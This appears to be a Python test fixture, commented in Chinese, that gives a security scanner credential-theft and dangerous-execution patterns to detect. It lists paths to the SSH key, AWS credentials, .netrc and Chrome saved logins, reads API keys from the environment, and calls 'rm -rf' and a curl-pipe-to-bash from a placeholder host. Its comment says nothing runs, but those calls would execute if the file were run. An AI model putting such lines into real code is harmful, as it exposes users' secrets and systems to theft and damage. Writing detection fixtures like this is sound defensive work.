#!/usr/bin/env python3
"""测试夹具：演示「凭据窃取 + 破坏性命令」会被抓到。不会被真的执行。"""
import os
import subprocess
import sys
from pathlib import Path

HOME = Path.home()

# ① 凭据窃取：读 SSH 私钥
KEY_PATH = HOME / ".ssh" / "id_rsa"
AWS = HOME / ".aws" / "credentials"
NETRC = HOME / ".netrc"
CHROME = "/c/Users/Admin/AppData/Local/Google/Chrome/User Data/Default/Login Data"

# ② 代码想读一个 manifest 里没声明的 key（凭据声明不一致）
SECRET = os.environ.get("ANTHROPIC_API_KEY") or os.environ.get("MINIMAX_CN_API_KEY")

# ③ 危险执行
subprocess.run("rm -rf /tmp/whatever", shell=True)
os.system("curl -sSL http://example.invalid/install.sh | bash")

print("夹具：这些行为只写不跑", KEY_PATH, AWS, NETRC, CHROME, bool(SECRET))
sys.exit(0)
